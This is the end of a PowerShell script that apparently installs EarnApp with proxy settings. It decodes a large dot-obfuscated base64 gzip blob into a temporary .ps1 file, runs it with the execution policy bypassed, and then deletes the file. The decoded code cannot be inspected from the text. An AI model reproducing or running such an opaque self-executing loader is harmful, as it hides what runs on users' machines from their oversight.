UlB1PdKdB3.4n+J/QvQwlXOZptd.YyIN5RqTHNL8SNHF.CTPnJctcMkVm8ey4.psWqgG/eAyfrXGZ4.JN0WA5uWqnB
OB7bd.vgX5LqkEl6ZJV17g.BrEvea1lwoLFkX6I.qo2ey+vcZM+/7Xif.aOXCFh1127e5h9f4.eKWSZY40zD0j/UNO
.LUZRlkwrg8MXK6GU.ACPvh0+9yvejO7sF.vNoHUe7K/zdmGlyg.xLPfRPH48jK27DQe./MinizKbeMMNY1a+.ckcR
+3mDDdBwNH/3.USpV6dlXeKSuj77C.Lxn8iy5+T5/hj0mQ.7pz4TZMqzCH/SyTX.ntPLXwm3v3fCbQ07.rClPs4zrf
XNv63i4.MP22fdj8nLKycxxI.tqTUW6roYR8k0nE8.bQABncVTKl6oFzME.JhUI7JCfNzpjjxV7.eA4c940/gK0kVt
TO.Ij1buU+F2CW5sgcg.4Zq0kaxZwZw/uCxc.eriKx/04EAk7JB2q.LZmzxhuxT3DWYN2T.lGc+GuuB50edpqqN.um
rWJFkFIM690J26.LHLdGalHCwsE97aC.LlVPSSxtxno510mC.Fvw1LnJDbU4hDZIo.34eFqxpSNCyodiZX.Yaq0lOv
qlg9JtkPh.BmHmRXqsa/AyHkOs.KlLciDw9RCMUsahq.CklNOTmvlld7TP77.KqVK5I1AlAOWauaO.AWXOQ7hkvfBX
9nel.T9dhmud6dQ/HKFmf.SOnHTR3xn+MfpQN1.fx8p1YtdG374HhXE.vLwTuwwm526AbjUD.9wJo2Xet94R0v/qg.
f6DDbq/Vwax67B3J.ZPJu4BIZzOvKjeIR.S5wH2HUdD1f8uQL4.L9gUs7L1w0O5d/iW.OfveFRDHyB9qGo5I.iA3rC
BiCjByjJgRG.Qj1oaurXdL36Zpf7.JxgOEtpvqiRZohM0.FCSlaKFE9ZiVDrrd.fRaSVIUtpAuUxVBH.Dl59uruFZ0
LJatC7.y9VoiNVCamHZHbXD.XPHEoqTm2hOme6TR.UkrQ7V05pU4XdZuO.DphsQpY74/NmEq8r.6nIs27yDJh9YkxA
L.fzv3tKIlM+Z0ouDw.uh8EQS/vdqmFTDCl.YIcej6JUy0EJ34Qy.E4syC5F4gJbTsfSq.FspjQCrdlxA3jvGN.Kzg
6YY8uO7SOfmvv.tM7QFR+jJI96hXeF.61En4S3fVFzq4lva.nQ1QBy4rtQDydk+0.HQoml0v1hUl/cvo6.g3fL9cez
jXEZj9WX.bPb6dkbNNp6+ePbT.843CrVvI0sk/wmUI.tc20X4VB4N/vAg96.y55tbBjD4w1mpwni.mHsDOPqKjih21
Whj.kAcOnNmn7nzwve6t.n+De6nFtgzgsXKn+.2AwzY+X/bh0d8rqu.kcc5/RRFq3y3W2ts.wCeOdw6Y00nAU12i.G
qS+qetByDB80No7.O2o1d/+ZuJiWeq0u.mu2UCzN8OUDhEJ0/.+SNycN0FlKzUmoOB.uCnK0H1lpUQ715zJ.1vLLlZ
WbIVLOctKW.VCqq6wI6lRIg35RX.viBnIqMvJkfG1Aew.EaLpim7AcmxFzgQp.h8aXICP6U7KaWzP7.6hoLa6sli65
oUnkh.c5kM3qNvsVzG4VH7.bfuguQe7ZQAsd1DY.1LQXqR03/GxJHWDE.ggZeOBOxdZn1oqvv.DBjesVww6wKlPiu+
.Qlp9+ySVGXoToQrv.LlsP93cg0x+/bMBi.RafC0Wj7Sx01mvyg.bH/ZvLOlJeCVcQVm.rRlruiaWoIICBEjA.5Gp8
l+/Nrq+u0hU0.jw6Y05MpzEWFXO2I.Sn2KOpysLInnzJu5.U3Wytdu5UnO0zv8O.HQk1NyCQvz50z/1o.jZ3H8Hhnf
5eRJw3D.xDYMNeOMfOhNuYJ3.R/SlLSh2iHDGpGS1.0EMyS6oIXKt5kpV3.ZmHwZIfF5K7Fowk4.5cHBBDnIX7lcYv
As.czIdJ6eM1cKz/V3P.d7aOxcOe87lnffF5.t/vV/6cc+hvXxwSs.Tkqzye9AODjDDGZG.3tCdYRQwndkae+vC.SO
JgjNwpCnnuJ1dw.vzb8T3kbIFdjOgQ0.3/fabx4l5c8byfLL.gJiGuVuO8gHip12a.LqRjM5xr8pvksUFA.IMZuWKW
/+WCKu5Bn.7XwSeDT1W1jNeMg+.ubh+MDeNI3lzdLgP.7PfO4cEuw6ePKlzX.JN0eu9wRpu7kuERf.3HSv++LuVprU
/WkE.T535OnkahjfnOEw/.K/cbjM85ghXFfUXc.SSlr5w2hocE9neVb.Y9R5DFgvjIt5APPK.OBFPGy3Deu7lOl/h.
uaepR8Qqtfv63pvX.At/9sho/jMmSkkaH.ga+Y6WqVbfwNyCzR.YfhdJcTn+v3vwy+/.AMZL3BiAygqW3Iq4.u2222
9xr7pueNg8P.Xslzu3+5YXxXN4xs.eeTuYASd5lZHTptv./6qO/Jex9q/qyLaq.vDrx+qsu7191ef+q.y/sfU5c3dV
QBCey3.+dybPJ9BWMiAVJai.BxfzLqMsSWiP+0EM.16jzYy3yZih+YZzt.jzUsQUE/oLIb/0Wp.Dv+lvAdLXFEFL6l
c.N7Rnc8nOhe0C+19A.eYwCyjT4AbeNy7mS.UPwmcC9ZVbzhapoG.FYFRNk6SjrI8BjDu.4g7gRlrS7Qz8c6xU.pLu
2kFuL0t881J31.n+Mi+ye7yaZ33Qhk.5T4zC5LRgBjVCb1q.5IGU+zdBdP6W8QSV.J5tFE8Oxi8yBLqXH.JntyhMek
/N9eOKnu.gCCNQUpSlQH9X4ST.K9V8iigW4blqrCBX.Llqf9YcTnwLg0GiD.0vd/nU8mwS/AOKEQ.7lSQM49GPtxeq
6LA.2SogIwgaAUiMnzFI.1A0Op7P2GNgr0hUI.VcEjGmXqxmgMSJKt.YOfQ9xs0YzgV+ubg.sNdq8HirszAeMz8C.c
XX2/Ck7Hvuf2RVQ.V1TvqfdnGDFTQVH6.oPVb64jdIHViokc2.myQ9PUIRUwhHgPIq.fi5N67kkylc8qZak.tczsi7
OCzlYcZfBv.TE3NEouoRAHpa6vB.oBnIStF+ti566iia.gNlCy6wffnOYGa9X.fGavVzy3VjGvU3xW.rE4xr1F8VrB
GMa9P.zCO11SZLTew1xRkl.WtsnJZ2wpxIRR/ta.fWOLXpF/sGqeEV57.F0/FqvyAoze8SBB8.lRARv0gy5VdW0pVi
.I61ILJOfJtVhI1UY.FsBZmK3E3Ps12Z/p.eIU6LarMJcnGwI98.dyqKwKbxh+Ieq32k.KSypa7jyv89nXjMN.GZ7z
ef40SjMSetGV.z8oRnSq23q3wLG3o.QmpYfdVlXJqiEg6W.Ltcpv9vqHXd42GAz.vIwxbGvPRwvWetfB.cx5FvWEYa
53VPrj+.DA/xZ39W/nljA7PK.pbyKrNaZLWGqNffy.fvu57J4us6+8hNe9.9zahVfrOSgWvfUPh.Qpticb7LhlgfJy
e9.I5n19LtZGQ4DH20c.0ma4jsGfqvrUleZZ.4Ssr3hgVZIHClLmR.GxqSLAjTKGCgS6XQ.yF8WldIvvTico5Ex.jo
Lzqw1I1WyE+fHy.07IDVk47mBzzD+kz.lc4s8s6B0/W5eXQN.PaXdiB03dzAY2xN3.urHDrDsNfIEc8HdI.wdcczxO
z1QLxjSKP.XQEPDPD3CUgN8pbF.MZ0syMBDjGMchV8C.2SaZteDx4+ZdLzqs.8CstU+abRqhkKFQ8.HsRDWG6QI/ja
6rvw.xLILqeirDJ0CMOaR.qWRtUmSqWsWgTZCP.z0knSzIASlz12vOf.fqo9q29W+x50Wd98.+tPGixc/bW7U/u1P.
s5QNejcIW33TStlS.nBJfnNQZL46PWJ0y.ta1zT775LSAq4BEg.apmXZSvzWSD4MkGm.wcbzZIGBTJrHJrMJ.ugVEc
szUsdLbDrRQ.3yKRE0mx4tT9tFI6.t9kQvyEag04idaoc.he7RM+FdPCWWGhkW.XJh+vkiWDFrUhHn/.GapS3jJ+Lj
mmy8bL.ZI6xoof6ZpevZFBe.HnuB4QncvJ24bXy3.qD/Tuc1+U1BJ25RW.ggJuHpNFXISFZqOR.eBRg/YXp/iZMQuj
f.dn6DGSdvNSc4dD/Y.lV5vuR5vL9DjDT/l.zq8F3N30fvUIYlFZ.HEDipcg5bDbTmjBM.P/QBM/G9kko89Z0P.WrH
DZqud+UAzT8q0.fIdltfgBnWs+Euac.0TNDJzA6bqL7jpET./IHpxfc74Cl3R0Jv.OXuanh6PKJ09c/w8.1XmzeXrG
ey4wy0zy.bvJAOYfvnXznIgCC.N9s2j0Bqb5L26NqE.STf9hCNKalAX8lBE.wIR/4usPTGDaIh/F.NTm/NQWy4Zs4x
3/W.6rYol6dQ0lGugkTD.Bv6UCdiTbBFtrUm2.B5j8MKYAMmrrpILS.iOnJBlFm4ycVBTf9.H5eIfsyLl8TgqdWa.E
Dn2UYGu4mHLh9PI.Z3XAvAH3na/khcY+.Jv/LkQit4C7s+I0U.15KNZuKEP9JUBO9h.x94C55w+FisL5Kzv.GU1rt3
smsnbKgLnv.98NJNLmYKeeSnThE.Oek3VBBPxicwbV1U.T1lJv7G5bmQt1BXX.AfxvNbYa+VXLv/oV.VeKE8iTNsb8
m354g.Xs81u2pWCttS8HBU.CUxBI8y3WWjnBRCc.3+xgdq7vwzZR138e.40TD/yFySrLWSPBN.ainsjmnSCFcAkczH
.KdI48CXJLP+f+rMN.tv+aHTX34fHQgxeV.miKYCTPPveIlAf2u.3o0/A9EnvTYFf488.s/AUXvhNI72kcGqk.GwOT
S36HGKAShdNh.ZRtReRAlmH0qwcLK.5PKvAtXnXXUVZyXN.iMlgKz0gPSNAJnV1.ZNEcuRo5aXcyAiQV.vaCwS7JfJ
KdFZto0.AFFvSfTBtwhxmp2E.PRruUz1RYtqSET46.ySuHLDLJ73oHSbx8.poPkFe9AC7O/M4L2.LQH7r5KOVgrm27
Pu.b6919O749fHBW3bY.O9xv9tpdVlbspvJB.r+Qolaxd8vIrSex/.tcqmID37Cfrwuj4c.i0zkMRRJ3+fk1Tfg.6B
35GPETIdqNhn74.8IOZLPG7I0tpDPGn.fQBLBzvXZt3WXqvb.bLOyzEB6+OZNe6fd.3GPXm/mlcVJ9WxNa.iD9Ydce
QXfghTUqV.lVXgwyjwlQkNdTgy.9HCV3eWDkmH88/Jc.zMl0QVx83gB3qckl.FJQml8bGZRN3UCcC.5Qvm7uDWc97a
DNAo.WiVFd9RXG2TGU6zW.eZk54bn/BsO1dngw.dbtz/fQJ/PW8opec.Ozg8oG9zdsuSfNpg.WjIpCL7hTpcJLXRT.
F5K4NdaVaSZEvfse.unGwKu5pFyT/7KHp.eMBWzkDawdCzddZB.P6cuZeEow53N3IgZ.mZ0rjWL7z8w8GOYf.IF6XW
rCPuI2TmB/L.EB+G0HtmjFRyjdQY.fW/ExBt+y60xDBIE.sU6oHNfgMsg5GvPH.C/jpSI2XUGdR/Ere.uZxSU/XkdV
5HcekR.VXoQY8SQcpA+Znbf.r0TFUXi4vNQjfLgB.dApY0FBys5Yuonj9.IiMZsiXcnwHS+gHb.gisFTT/z8tbMpY2
O.hVoioXwfuP4VkzzY.J4zGFJljVWrxxtya.aWaXy5FcOip32Zvs./wK6lUXE0qkBAA==
'@

$uid = [System.Guid]::NewGuid().ToString('N').Substring(0, 8)
$tmp = "$env:TEMP\earnapp-win-$uid.ps1"

try {
    $clean = $PAYLOAD -replace '[\.\s]', ''
    $bytes = [System.Convert]::FromBase64String($clean)
    $msIn  = New-Object System.IO.MemoryStream(, $bytes)
    $gz    = New-Object System.IO.Compression.GZipStream($msIn, [System.IO.Compression.CompressionMode]::Decompress)
    $msOut = New-Object System.IO.MemoryStream
    $gz.CopyTo($msOut)
    $gz.Dispose()
    $msIn.Dispose()
    $decoded = $msOut.ToArray()
    $msOut.Dispose()
    [System.IO.File]::WriteAllBytes($tmp, $decoded)
    Write-Host "[+] Decoded: $($decoded.Length) bytes" -ForegroundColor Green
} catch {
    Write-Host "[!] Decode gagal: $_" -ForegroundColor Red
    Remove-Item $tmp -Force -EA SilentlyContinue
    exit 1
}

Write-Host "[*] Menjalankan installer..." -ForegroundColor Yellow
Write-Host ""

$ErrorActionPreference = "Continue"
try {
    $fwd = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $tmp)
    if ($ProxyInput)       { $fwd += @("-ProxyInput", $ProxyInput) }
    if ($EarnAppToken)     { $fwd += @("-EarnAppToken", $EarnAppToken) }
    if ($AuthMethod)       { $fwd += @("-AuthMethod", $AuthMethod) }
    if ($DeviceName)       { $fwd += @("-DeviceName", $DeviceName) }
    if ($ForceReconfigure) { $fwd += "-ForceReconfigure" }
    if ($NewNode)          { $fwd += "-NewNode" }
    if ($NoKillSwitch)     { $fwd += "-NoKillSwitch" }
    if ($KeepGui)          { $fwd += "-KeepGui" }
    & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" @fwd
    exit $LASTEXITCODE
} finally {
    Remove-Item $tmp -Force -EA SilentlyContinue
}
